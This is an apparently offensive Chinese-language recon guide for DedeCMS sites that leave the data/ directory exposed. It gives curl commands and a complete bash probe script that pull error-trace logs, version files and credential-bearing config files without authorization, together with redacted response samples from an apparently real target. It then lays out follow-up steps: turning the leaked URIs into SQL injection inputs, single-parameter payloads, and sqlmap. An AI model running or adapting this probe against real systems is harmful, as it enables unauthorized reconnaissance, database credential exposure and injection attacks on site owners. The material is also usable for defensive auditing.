# DedeCMS /data 目录未授权信息泄露 —— 探针 + 判据

目标：DedeCMS（DedeCms）把 data/ 目录放在 web 根下的部署（V5.7 SP1 / 20140305 及同代版本）
收益：匿名读取 /data/mysql_error_trace.inc → 历史全站请求 URI 与参数；ver.txt → 精确 build 日期。
定位：信息泄露 / 侦察铺垫，本身不给 shell，但能直接产出后续注入与未授权测试的接口清单。

## 1) 三个核心 GET（无需任何头部/凭据）

curl -sS -k -m 20 "https://TARGET/data/mysql_error_trace.inc" -o trace.inc
curl -sS -k -m 20 "https://TARGET/data/admin/ver.txt"
curl -sS -k -m 20 "https://TARGET/data/admin/allowurl.txt"

命中判据（三者互相印证）：
- trace.inc：HTTP 200，Content-Type 常见 application/octet-stream，body 以 `<php exit();` 开头，
  每条记录形如：
      Page: /plus/count.php?view=yes&aid=21285&mid=19
      Error: DedeCms错误警告：<font color='red'>连接数据库失败，可能数据库密码不对或数据库服务器出错！</font>
      Time2023-12-01 09:47:08
  注意：文件内容是 PHP 源码（首行 exit() 只防执行），所以只能下载读取，不要指望浏览器渲染出结构。
- ver.txt：200，body 是 8 位 build 日期（如 20140305 = V5.7 SP1）。这是版本判定的最硬证据。
- allowurl.txt：200，body 为 www.dedecms.com / www.desdev.cn / bbs.dedecms.com，说明是默认安装未被清理。

## 2) 一键探针脚本

#!/usr/bin/env bash
# usage: bash dedecms_data_dir_recon.sh https://TARGET
T="${1:?usage: $0 https://TARGET}"; T="${T%/}"
UA='Mozilla/5.0'
hit=0

get() { curl -sS -k -m 20 -A "$UA" -o "$2" -w '%{http_code} %{size_download}' "$T$1"; }

echo "== [1] mysql_error_trace.inc"
r=$(get /data/mysql_error_trace.inc trace.inc)
echo "  $r"
if [ "${r%% *}" = "200" ] && grep -q '^Page: ' trace.inc; then
  echo "  HIT records=$(grep -c '^Page: ' trace.inc) bytes=$(wc -c < trace.inc)"
  grep '^Page: ' trace.inc | sed 's/^Page: //' | sort -u > leaked_uris.txt
  echo "  unique URIs -> leaked_uris.txt ($(wc -l < leaked_uris.txt))"
  hit=1
fi

echo "== [2] /data/admin/ver.txt"
get /data/admin/ver.txt ver.txt; echo; head -c 40 ver.txt; echo

echo "== [3] /data/admin/allowurl.txt"
get /data/admin/allowurl.txt allowurl.txt; echo; head -c 80 allowurl.txt; echo

echo "== [4] 高危对照项（读不到属正常，读到=直接拿库凭据）"
for f in /data/config.cache.inc.php /data/common.inc.php /data/backupdata/; do
  printf '  %-34s ' "$f"; curl -sS -k -m 15 -A "$UA" -o /dev/null -w '%{http_code} %{size_download}\n' "$T$f"
done

echo "== [5] 目录占位判据（200+3B 'dir' = 存在但不可列举，不是漏洞）"
for d in /data/ /data/cache/ /data/textdata/ /data/tplcache/ /data/admin/ /data/sessions/; do
  b=$(mktemp); printf '  %-20s ' "$d"
  curl -sS -k -m 15 -A "$UA" -o "$b" -w '%{http_code} %{size_download} ' "$T$d"; head -c 20 "$b"; echo; rm -f "$b"
done

[ "$hit" = 1 ] && echo "[+] DedeCMS data/ 未授权读取成立" || echo "[-] 未命中：见正文失败原因"

## 3) 真实回显样本（脱敏，仅证明形态）

GET /data/mysql_error_trace.inc  → 200 / 103314 B
<?php  exit();
/*
Page: /plus/count.php?view=yes&aid=21285&mid=19
Error: DedeCms错误警告：<font color='red'>连接数据库失败，可能数据库密码不对或数据库服务器出错！</font>
Time2023-12-01 09:47:08
*/
共 419 条记录，2023-12-01 ~ 2025-06-19；
按路径聚合：/plus/count.php 356 条、/plus/star_ajax.php 62 条、/plus/arcmulti.php 1 条。

GET /data/admin/ver.txt            → 200 / 8 B          "20140305"
GET /data/admin/allowurl.txt       → 200 / 47 B         "www.dedecms.com / www.desdev.cn / bbs.dedecms.com"
GET /data/                         → 403 / 146 B        403 拦截页
GET /data/cache/ (及 textdata/tplcache/admin/sessions) → 200 / 3 B  "dir"
GET /data/common.inc.php , /data/config.cache.inc.php   → 403 / 146 B

## 4) 拿到清单之后怎么用

# 抽参数与接口，作为注入/未授权测试的输入
grep '^Page: ' trace.inc | sed 's/^Page: //' | sort -u > leaked_uris.txt

# 典型 DedeCMS /plus/* 前端接口（泄露样本里高频出现）
#   /plus/count.php?view=yes&aid=<id>&mid=<id>      回显 document.write('<点击数>')
#   /plus/star_ajax.php?id=<aid>                    回显评分 JSON
#   /plus/arcmulti.php?mtype=0&pnum=<n>&tagid=<tag>&callback=<jsonp>
# 这些接口在泄露清单里出现说明站点仍在用，先做单参数矩阵（1 / 0 / 1' / 1 AND 1=1）再上 sqlmap。

## 5) 失败时的常见原因（按概率排）

1) 已修：nginx/宝塔对 /data/*.inc 加了 deny → 403（常见 146B 的 403 页）。此时 trace 与 ver.txt 都不可读，直接放弃本条。
2) 该站 MySQL 从未连接失败过 → trace 文件 0 字节或 404；但 ver.txt / allowurl.txt 通常仍可读，先拿版本再决定是否打该版本 nday。
3) trace 被运维清理/轮转 → 404 或只有最近几条，价值下降但仍能确认 data/ 暴露面。
4) 非默认部署（data/ 被移出 web 根，或整站走纯静态 CDN）→ 全部 404。
5) 目标不是 DedeCMS → 用 /data/admin/ver.txt 的 8 位日期格式先判产品，别硬套。
6) CDN 缓存了 403/404 → 加随机 query（?x=rand）重试一次再下结论。

## 6) 注意 / 误报排除

- /data/cache/ 等子目录返回 200 + 3 字节 "dir"：这是防护层占位回复，**不是目录遍历**，不要写进报告。
- 只有真正出现 `<php exit();` + `Page:` 结构的 mysql_error_trace.inc，或 config.cache.inc.php 的序列化内容，才算读到了真实文件。
- config.cache.inc.php / common.inc.php 可读时属于更高级别（内含数据库账号口令），需立即升级处置；本环境为 403，别把它当已通。
